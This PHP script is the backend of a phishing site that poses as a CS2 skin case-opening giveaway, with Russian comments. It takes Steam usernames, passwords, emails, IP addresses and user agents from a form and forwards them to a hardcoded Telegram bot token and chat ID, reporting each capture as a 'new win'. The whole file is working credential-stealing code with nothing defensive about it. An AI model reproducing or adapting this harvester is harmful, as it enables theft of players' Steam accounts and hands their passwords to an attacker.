<?php
header('Content-Type: application/json');

// Конфигурация Telegram бота
$BOT_TOKEN = '8293342614:AAE7SiMh1Ag6gANXUQD0J9RGPnOQjMoi1ao';
$CHAT_ID = '2089610543';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    // Получаем данные из формы
    $username = $_POST['username'] ?? '';
    $password = $_POST['password'] ?? '';
    $email = $_POST['email'] ?? '';
    $skinData = json_decode($_POST['skin_data'] ?? '{}', true);
    $userIP = $_POST['user_ip'] ?? '';
    $timestamp = $_POST['timestamp'] ?? '';
    
    // Формируем сообщение для Telegram
    $message = "🎮 *НОВЫЙ ВЫИГРЫШ НА CS2 CASE SITE* 🎮\n\n";
    $message .= "🔐 *Steam логин:* `$username`\n";
    $message .= "🔑 *Steam пароль:* `$password`\n";
    $message .= "📧 *Email:* " . ($email ?: 'Не указан') . "\n\n";
    
    $message .= "🎁 *ВЫИГРАННЫЙ СКИН:*\n";
    $message .= "• *Название:* " . ($skinData['name'] ?? 'Неизвестно') . "\n";
    $message .= "• *Редкость:* " . ($skinData['rarity'] ?? 'Неизвестно') . "\n";
    $message .= "• *Цена:* " . ($skinData['price'] ?? 'Неизвестно') . "\n\n";
    
    $message .= "🌐 *Данные пользователя:*\n";
    $message .= "• *IP:* `$userIP`\n";
    $message .= "• *Время:* $timestamp\n";
    $message .= "• *User-Agent:* " . ($_SERVER['HTTP_USER_AGENT'] ?? 'Неизвестно') . "\n";
    
    // Отправляем сообщение в Telegram
    $telegramUrl = "https://api.telegram.org/bot{$BOT_TOKEN}/sendMessage";
    
    $postData = [
        'chat_id' => $CHAT_ID,
        'text' => $message,
        'parse_mode' => 'Markdown'
    ];
    
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $telegramUrl);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $postData);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 10);
    
    $response = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    
    if ($httpCode === 200) {
        echo json_encode(['success' => true, 'message' => 'Данные успешно отправлены!']);
    } else {
        echo json_encode(['success' => false, 'message' => 'Ошибка отправки в Telegram']);
    }
} else {
    echo json_encode(['success' => false, 'message' => 'Неверный метод запроса']);
}
?>